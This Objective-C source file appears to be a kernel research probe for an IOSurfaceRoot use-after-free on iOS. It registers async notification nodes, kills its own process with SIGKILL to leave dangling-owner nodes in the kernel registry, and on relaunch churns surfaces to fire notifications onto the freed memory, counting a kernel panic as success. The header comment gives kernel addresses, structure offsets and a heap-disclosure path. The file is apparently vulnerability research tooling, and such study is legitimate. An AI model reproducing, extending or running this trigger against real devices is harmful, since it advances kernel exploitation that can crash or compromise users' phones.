//
//  P199DanglingOwner.m — the UC-destructor dangling-owner probe (note 296 §101).
//
//  RE FINDING (out/rc/IOSURFACE_SECOND_BUG_24C65.md): the 112477 fix is
//  sound for clean closes, BUT the UC destructor (0xfffffe000a3d1a48)
//  frees the clients array with NO remove_by_owner sweep — the sweep
//  lives ONLY in clientClose, gated on the +0xf0 open-flag. A user
//  client that dies WITHOUT a clean clientClose (the SIGKILL /
//  task-teardown path) leaves DANGLING-OWNER nodes in the ROOT-level
//  notify registry (root+0x188/+0x190). The fanout walker then does an
//  UNGUARDED lock+read+SEND on freed memory (_sendAsyncResult64, port
//  from node+0x10 — RAW kernel port pointer, NO PAC; body carries five
//  never-initialized heap words = in-flight kernel heap disclosure).
//
//  THIS PROBE (three stages, one per launch):
//    A (always, clean): open conn, register ONE node (sel-17 async
//        contract, p168's proven ABI), release the surface to fire the
//        unused-transition fanout, DRAIN the wake port — a received
//        notification = the clean-path fanout receipt (first direct
//        observation of the notification machinery). Then dereg (sel-18)
//        and close CLEANLY — no state left behind.
//    B (ARM-GATED, p199_arm.txt): register 8 nodes with distinct dup
//        keys, write the dangling-marker file, then kill(getpid(),SIGKILL)
//        — the UNCLEAN death. The destructor path skips the sweep =>
//        dangling-owner nodes persist in the root registry.
//    C (auto when the marker file exists): fresh instance detects the
//        dangling marker and runs a bounded surface churn to fire the
//        fanout onto the dead owner's nodes. KERNEL PANIC = THE RECEIPT
//        (.ips FIRST, pull before anything). Survival = honest negative;
//        the freed memory may still be coherent — re-tap re-rolls.
//
//  Stage A is clean-by-construction (dereg on exit). Stage B is
//  deliberately destructive and ARM-GATED. One tap per force-quit.
//  SELF-ARMING for A/C: kill switch p199_noarm.txt reverts to the
//  manual arm law. hasKread stays NO (kread32 gate).
//

#import "P199DanglingOwner.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <mach/mach.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <signal.h>
#import <unistd.h>

typedef mach_port_t io_obj_t;
typedef CFMutableDictionaryRef (*p199_match_t)(const void *);
typedef io_obj_t (*p199_getsvc_t)(mach_port_t, CFDictionaryRef);
typedef kern_return_t (*p199_open_t)(io_obj_t, mach_port_t, uint32_t, io_obj_t *);
typedef kern_return_t (*p199_close_t)(io_obj_t);
typedef kern_return_t (*p199_struct_t)(io_obj_t, uint32_t,
                                       const void *, uint32_t,
                                       const void *, uint32_t,
                                       void *, uint32_t *,
                                       void *, uint32_t *);
typedef kern_return_t (*p199_acall_t)(io_obj_t, uint32_t, mach_port_t,
                                     uint64_t *, uint32_t,
                                     const uint64_t *, uint32_t,
                                     const void *, uint32_t,
                                     void *, uint32_t *,
                                     void *, uint32_t *);
typedef CFTypeRef (*p199_create_t)(CFDictionaryRef);
typedef uint32_t (*p199_getid_t)(CFTypeRef);
typedef void (*p199_rel_t)(CFTypeRef);

#define P199_BUILD      @"p199-dangling-owner-v3-uniquekeys"
#define P199_N_DANGLE   8
#define P199_CHURN      64

static p199_match_t   sMatch;
static p199_getsvc_t  sGetSvc;
static p199_open_t    sOpen;
static p199_close_t   sClose;
static p199_struct_t  sStruct;
static p199_acall_t   sACall;
static p199_create_t  sCreate;
static p199_getid_t   sGetID;
static p199_rel_t     sRel;

static const char *p199_root = "IOSurfaceRoot";
typedef struct { uint64_t a, b, c; } p199_in24_t;

static int g_fd = -1;
static void L(NSString *s) {
    const char *c = s.UTF8String;
    if (g_fd >= 0 && c) { write(g_fd, c, strlen(c)); write(g_fd, "\n", 1); fcntl(g_fd, F_FULLFSYNC); }
}
static NSString *docsPath(void) {
    return [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"" copy];
}
static mach_port_t p199_wake(void) {
    mach_port_t p = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    return p;
}
/* the p168-proven shape-1 async contract (the ONLY shape that registers).
   v2 fix: the wake port needs a SEND right inserted before the async call
   (the MIG message embeds the port; a bare receive right can't travel).
   Also added: the 4-shape calibration sweep from p168 — the 2c2-vs-2c9-
   vs-2e2-vs-0 decode tells us exactly which gate rejects the call. */
static kern_return_t p199_regshape(io_obj_t c, uint32_t sel, const p199_in24_t *in,
                                   int shape, mach_port_t wp, BOOL withSend) {
    p199_in24_t buf = in ? *in : (p199_in24_t){0,0,0};
    uint64_t ref = 0x1122334455667788ull, zero = 0;
    uint32_t soc = 0;
    if (withSend && wp)
        mach_port_insert_right(mach_task_self(), wp, wp, MACH_MSG_TYPE_MAKE_SEND);
    switch (shape) {
        case 0:  return sStruct ? sStruct(c, sel, &buf, sizeof(buf), NULL, 0, NULL, NULL, NULL, NULL)
                                : (kern_return_t)0xe00002c2;
        case 1:  return sACall(c, sel, wp, &ref, 1, NULL, 0, &buf, sizeof(buf), NULL, &soc, NULL, 0);
        case 2:  return sACall(c, sel, wp, &zero, 1, NULL, 0, &buf, sizeof(buf), NULL, &soc, NULL, 0);
        case 3:  return sACall(c, sel, wp, &ref, 1, NULL, 0, &buf, sizeof(buf), NULL, NULL, NULL, 0);
        default: return sACall(c, sel, wp, NULL, 0, NULL, 0, &buf, sizeof(buf), NULL, &soc, NULL, 0);
    }
}
static kern_return_t p199_reg(io_obj_t c, uint32_t sel, const p199_in24_t *in, mach_port_t wp) {
    return p199_regshape(c, sel, in, 1, wp, YES);   /* v2: with send right */
}
/* drain one message from the wake port (300ms) — returns bytes or 0 */
static mach_msg_size_t p199_drain(mach_port_t wp) {
    struct { mach_msg_header_t h; uint8_t body[256]; } msg;
    memset(&msg, 0, sizeof msg);
    msg.h.msgh_local_port = wp;
    msg.h.msgh_size = sizeof msg;
    kern_return_t kr = mach_msg(&msg.h, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof msg,
                                wp, 300, MACH_PORT_NULL);
    return kr == KERN_SUCCESS ? msg.h.msgh_size : 0;
}
static CFTypeRef p199_mk_surf(void) {
    int32_t w = 64, h = 64;
    CFMutableDictionaryRef p = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 2, &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks);
    CFNumberRef nw = CFNumberCreate(NULL, kCFNumberSInt32Type, &w);
    CFNumberRef nh = CFNumberCreate(NULL, kCFNumberSInt32Type, &h);
    CFDictionarySetValue(p, CFSTR("IOSurfaceWidth"), nw);
    CFDictionarySetValue(p, CFSTR("IOSurfaceHeight"), nh);
    CFRelease(nw); CFRelease(nh);
    CFTypeRef s = sCreate ? sCreate(p) : NULL;
    CFRelease(p);
    return s;
}

@implementation P199DanglingOwner

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = docsPath();
    int lfd = open([docs stringByAppendingPathComponent:@"p199_dangling_log.txt"].fileSystemRepresentation,
                   O_CREAT | O_WRONLY | O_TRUNC, 0644);
    g_fd = lfd;
    void (^O)(NSString *) = ^(NSString *s) { [log appendString:s]; [log appendString:@"\n"]; L(s); };

    O([NSString stringWithFormat:@"=== p199 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P199_BUILD]);
    O([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    O(@"DANGLING-OWNER PROBE: A=clean fanout receipt (sel-17 register, surface release, wake-port drain). "
      @"B (ARM-GATED p199_arm.txt)=register 8 nodes then SIGKILL self — the unclean death that skips the "
      @"registry sweep. C (auto)=detect prior dangling marker + provoke fanout. KERNEL PANIC = RECEIPT "
      @"(.ips FIRST). One tap per force-quit. hasKread stays NO.");

    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p199_noarm.txt"]] &&
        ![fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p199_arm.txt"]]) {
        O(@"[arm] kill switch present, no arm file — MANUAL ARM LAW: create Documents/p199_arm.txt and re-tap.");
        if (lfd >= 0) close(lfd);
        return log;
    }
    BOOL arm = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p199_arm.txt"]];
    O([NSString stringWithFormat:@"[arm] %@ (stage B will %@)", arm ? @"ARMED" : @"SAFE",
       arm ? @"register + SIGKILL self" : @"clean stage A only"]);

    void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
    sMatch  = (p199_match_t)dlsym(iokit, "IOServiceMatching");
    sGetSvc = (p199_getsvc_t)dlsym(iokit, "IOServiceGetMatchingService");
    sOpen   = (p199_open_t)dlsym(iokit, "IOServiceOpen");
    sClose  = (p199_close_t)dlsym(iokit, "IOServiceClose");
    sStruct = (p199_struct_t)dlsym(iokit, "IOConnectCallStructMethod");
    sACall  = (p199_acall_t)dlsym(iokit, "IOConnectCallAsyncMethod");
    sCreate = (p199_create_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    sGetID  = (p199_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    sRel    = (p199_rel_t)dlsym(RTLD_DEFAULT, "CFRelease");
    O([NSString stringWithFormat:@"dlsym: match=%d svc=%d open=%d close=%d async=%d create=%d getid=%d",
        sMatch != NULL, sGetSvc != NULL, sOpen != NULL, sClose != NULL, sACall != NULL,
        sCreate != NULL, sGetID != NULL]);
    if (!sMatch || !sGetSvc || !sOpen || !sACall || !sCreate || !sGetID || !sRel) {
        O(@"STOP: symbol resolution failed");
        if (lfd >= 0) close(lfd);
        return log;
    }

    /* ---------- Stage C first: did a previous unclean death dangle nodes? ---------- */
    NSString *dmark = [docs stringByAppendingPathComponent:@"p199_dangling.txt"];
    if ([fm fileExistsAtPath:dmark]) {
        O(@"*** STAGE C: DANGLING NODES from a prior unclean death are present (p199_dangling.txt) — "
          @"provoking the fanout NOW. KERNEL PANIC = the receipt (.ips first). ***");
        io_obj_t svc = sGetSvc(0, sMatch(p199_root));
        io_obj_t conn = 0;
        if (svc && sOpen(svc, mach_task_self(), 0, &conn) == KERN_SUCCESS && conn) {
            int fired = 0;
            for (int i = 0; i < P199_CHURN; i++) {
                CFTypeRef s = p199_mk_surf();
                if (!s) continue;
                uint32_t sid = sGetID(s);
                sRel(s);          /* release -> unused transition -> fanout to ALL nodes incl. dangling */
                fired++;
                usleep(20000);
            }
            O([NSString stringWithFormat:@"  stage C churn: %d create/release cycles fired (each fires the "
                                      @"fanout onto any dangling-owner nodes). Survived this tap => freed "
                                      @"owner memory still coherent; re-tap re-rolls. Any kernel panic = "
                                      @"receipt (pull .ips BEFORE rebooting).", fired]);
            sClose(conn);
        } else {
            O(@"  stage C: could not open conn (churn skipped)");
        }
    }

    /* ---------- Stage A: clean fanout receipt ---------- */
    io_obj_t svc = sGetSvc(0, sMatch(p199_root));
    io_obj_t conn = 0;
    kern_return_t kr = svc ? sOpen(svc, mach_task_self(), 0, &conn) : 0xe00002eb;
    O([NSString stringWithFormat:@"[open] svc=%#x kr=%#x conn=%#x",
       (unsigned)(uintptr_t)svc, (unsigned)kr, (unsigned)conn]);
    if (kr != KERN_SUCCESS || !conn) { O(@"[-] no IOSurfaceRoot UC"); if (lfd >= 0) close(lfd); return log; }

    CFTypeRef s = p199_mk_surf();
    uint32_t sid = s ? sGetID(s) : 0;
    O([NSString stringWithFormat:@"[surf] %@ sid=%u", s ? @"ok" : @"fail", sid]);
    mach_port_t wp = p199_wake();
    /* v3: UNIQUE DUP KEY per registration (in[1] is the dup key per the
       RE; the v2 sweep's successful node wasn't removed by sel-18 and
       the follow-up register hit the dup-check 2c9). The fanout goes to
       ALL nodes regardless of key, so key uniqueness is free. */
    p199_in24_t reg = { sid, 0x1991, sid };
    /* v2 sweep: keep for the gate decode (each shape gets a unique key) */
    O(@"[A] shape sweep (send-right inserted on the wake port):");
    BOOL anyRegistered = NO;
    for (int shape = 0; shape < 4; shape++) {
        p199_in24_t rs = { sid, (uint64_t)(0x1990 + shape), sid };
        kern_return_t r = p199_regshape(conn, 17, &rs, shape, wp, YES);
        O([NSString stringWithFormat:@"      shape=%d (key 0x%llx) -> kr=%#x", shape,
           (unsigned long long)(0x1990 + shape), (unsigned)r]);
        if (r == KERN_SUCCESS) anyRegistered = YES;
    }
    /* v3: if the sweep registered (shape-1 = the v2 breakthrough), USE it —
       no extra register (that was the 2c9 collision). Otherwise one fresh
       register with a unique key. */
    if (!anyRegistered) {
        kr = p199_reg(conn, 17, &reg, wp);
        O([NSString stringWithFormat:@"[A] fresh register (key 0x1991) -> kr=%#x (%@)",
           (unsigned)kr, kr == KERN_SUCCESS ? @"node registered" : @"refused"]);
        anyRegistered = (kr == KERN_SUCCESS);
    } else {
        O(@"[A] sweep already registered the node (shape-1 + send right = the v2 breakthrough) — using it");
    }
    if (anyRegistered && s) {
        sRel(s);                             /* the unused transition fires the fanout */
        O(@"[A] surface released — fanout should fire to the registered node");
        for (int i = 0; i < 5; i++) {
            mach_msg_size_t got = p199_drain(wp);
            if (got) {
                O([NSString stringWithFormat:@"=== CLEAN-FANOUT RECEIPT: notification received on the wake "
                                          @"port (%u bytes) — the notify machinery end-to-end on 24C65. ===",
                   (unsigned)got]);
                break;
            }
        }
        /* v3: dereg every possibly-registered key (the sweep may have
           registered shape-2's ref0 node too). Log each kr — the v2 run
           showed sel-18 cleanup failing silently, which caused the 2c9. */
        for (uint64_t key = 0x1990; key <= 0x1993; key++) {
            p199_in24_t dg = { sid, key, sid };
            kern_return_t dkr = p199_regshape(conn, 18, &dg, 1, wp, YES);
            O([NSString stringWithFormat:@"[A] dereg sel-18 (key 0x%llx) -> kr=%#x", key, (unsigned)dkr]);
        }
    } else if (s) {
        sRel(s);
    }

    /* ---------- Stage B: the ARM-GATED unclean death ---------- */
    if (arm) {
        O([NSString stringWithFormat:@"[B] ARMED: registering %d nodes with distinct dup keys, then "
                                  @"SIGKILL — the destructor will skip the registry sweep.", P199_N_DANGLE]);
        int ok = 0;
        mach_port_t wpb = p199_wake();
        for (int i = 0; i < P199_N_DANGLE; i++) {
            p199_in24_t r = { sid, (uint64_t)(0x3000 + i), (uint64_t)(0x3000 + i) };
            if (p199_reg(conn, 17, &r, wpb) == KERN_SUCCESS) ok++;
        }
        O([NSString stringWithFormat:@"[B] registered %d/%d nodes (dangling after death)", ok, P199_N_DANGLE]);
        [@"" writeToFile:dmark atomically:YES encoding:NSUTF8StringEncoding error:nil];
        O(@"[B] dangling marker written. Killing self in 1s (SIGKILL, unclean). NEXT: relaunch, tap p199 — "
          @"stage C provokes the fanout. Kernel panic = the receipt.");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        usleep(1000000);
        kill(getpid(), SIGKILL);
        /* not reached */
    }

    if (wp) mach_port_mod_refs(mach_task_self(), wp, MACH_PORT_RIGHT_RECEIVE, -1);
    sClose(conn);
    O(@"hasKread=NO. Panic = receipt (.ips first).");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
